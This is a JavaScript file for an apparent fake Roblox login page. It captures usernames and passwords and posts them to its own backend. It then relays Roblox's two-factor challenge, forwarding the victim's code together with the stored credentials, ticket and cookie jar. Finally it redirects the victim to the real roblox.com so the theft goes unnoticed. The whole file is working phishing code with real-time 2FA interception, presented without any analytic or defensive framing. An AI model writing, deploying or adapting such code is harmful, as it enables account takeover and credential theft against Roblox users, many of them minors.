const ROBLOX = "https://www.roblox.com";
const API = "/api";

const loginForm =
  document.getElementById("login-form");
const usernameInput =
  document.getElementById("login-username");
const passwordInput =
  document.getElementById("login-password");
const loginError =
  document.getElementById("login-form-error");
const loginButton =
  document.getElementById("login-button");

const tfaForm =
  document.getElementById("tfa-form");
const tfaCode =
  document.getElementById("tfa-code");
const tfaSend =
  document.getElementById("tfa-send");
const tfaStatus =
  document.getElementById("tfa-status");
const tfaHint =
  document.getElementById("tfa-hint");

const otpEmail =
  document.getElementById("otp-email");
const otpSend =
  document.getElementById("otp-send");
const otpStatus =
  document.getElementById("otp-status");

let pending = {
  username: "",
  password: "",
  ticket: "",
  jar: "",
};

let busy = false;

function show(element) {
  if (element) {
    element.classList.remove("hidden");
  }
}

function hide(element) {
  if (element) {
    element.classList.add("hidden");
  }
}

function closeModals() {
  [
    "sso-modal",
    "otp-modal",
    "quick-modal",
    "tfa-modal",
  ].forEach((id) => {
    hide(document.getElementById(id));
  });
}

async function post(path, payload) {
  const response = await fetch(API + path, {
    method: "POST",
    headers: {
      "content-type": "application/json",
    },
    body: JSON.stringify(payload),
  });

  const text = await response.text();

  try {
    return JSON.parse(text);
  } catch {
    throw new Error(
      "The backend returned an invalid response."
    );
  }
}

function showLoginError(message) {
  loginError.textContent =
    message || "Incorrect username or password.";
  show(loginError);
}

async function handleResult(data) {
  if (data.ok) {
    loginButton.textContent = "Logged in ✓";
    window.location.href =
      ROBLOX + "/home";
    return;
  }

  if (data.twoFactor) {
    pending.ticket = data.ticket || "";
    pending.jar = data.jar || "";

    tfaHint.textContent =
      data.mediaType === "Authenticator"
        ? "Enter the code from your authenticator app."
        : data.mediaType === "SMS"
        ? "Enter the code sent to your phone."
        : "Enter the code sent to your email.";

    tfaCode.value = "";
    hide(tfaStatus);

    show(
      document.getElementById("tfa-modal")
    );

    tfaCode.focus();
    return;
  }

  if (data.challenge) {
    showLoginError(
      "Roblox requested a CAPTCHA that the server could not complete."
    );
    return;
  }

  showLoginError(
    data.error ||
      "Incorrect username or password."
  );
}

loginForm.addEventListener(
  "submit",
  async function (event) {
    event.preventDefault();

    if (busy) return;

    const username =
      usernameInput.value.trim();
    const password =
      passwordInput.value;

    if (!username || !password) {
      showLoginError(
        "Username and password required"
      );
      return;
    }

    busy = true;

    pending = {
      username,
      password,
      ticket: "",
      jar: "",
    };

    loginButton.disabled = true;
    loginButton.textContent =
      "Logging in…";

    hide(loginError);

    try {
      const data = await post("/login", {
        username,
        password,
      });

      await handleResult(data);
    } catch (error) {
      showLoginError(
        error.message ||
          "Network error — try again."
      );
    } finally {
      busy = false;
      loginButton.disabled = false;
      loginButton.textContent = "Log In";
    }
  }
);

tfaForm.addEventListener(
  "submit",
  async function (event) {
    event.preventDefault();

    if (busy) return;

    const code = tfaCode.value.trim();

    if (!code) return;

    busy = true;
    tfaSend.disabled = true;
    hide(tfaStatus);

    try {
      const data = await post("/2fa", {
        username: pending.username,
        password: pending.password,
        ticket: pending.ticket,
        jar: pending.jar,
        code,
      });

      if (
        !data.ok &&
        !data.twoFactor
      ) {
        tfaStatus.textContent =
          data.error ||
          "Incorrect or expired verification code.";

        show(tfaStatus);
        return;
      }

      await handleResult(data);
    } catch (error) {
      tfaStatus.textContent =
        error.message ||
        "Network error — try again.";

      show(tfaStatus);
    } finally {
      busy = false;
      tfaSend.disabled = false;
    }
  }
);

const modalButtons = {
  "otp-open": "otp-modal",
  "quick-open": "quick-modal",
  "sso-open": "sso-modal",
};

for (const [buttonId, modalId] of Object.entries(
  modalButtons
)) {
  const button =
    document.getElementById(buttonId);

  if (button) {
    button.addEventListener(
      "click",
      function () {
        closeModals();

        if (buttonId === "otp-open") {
          otpStatus.textContent = "";
          hide(otpStatus);
        }

        show(
          document.getElementById(modalId)
        );
      }
    );
  }
}

document
  .querySelectorAll("[data-close-modal]")
  .forEach(function (button) {
    button.addEventListener(
      "click",
      closeModals
    );
  });

document
  .querySelectorAll(".rbx-modal-backdrop")
  .forEach(function (backdrop) {
    backdrop.addEventListener(
      "click",
      function (event) {
        if (event.target === backdrop) {
          closeModals();
        }
      }
    );
  });

document
  .querySelectorAll("[data-roblox-login]")
  .forEach(function (button) {
    button.addEventListener(
      "click",
      function () {
        window.location.href =
          ROBLOX + "/Login";
      }
    );
  });

if (otpEmail) {
  otpEmail.addEventListener(
    "input",
    function () {
      otpSend.disabled =
        !otpEmail.value.trim();
    }
  );
}

document
  .getElementById("otp-form")
  .addEventListener(
    "submit",
    function (event) {
      event.preventDefault();

      otpStatus.textContent =
        "Use roblox.com for a real one-time code.";

      show(otpStatus);
    }
  );

document.addEventListener(
  "keydown",
  function (event) {
    if (event.key === "Escape") {
      closeModals();
    }
  }
);
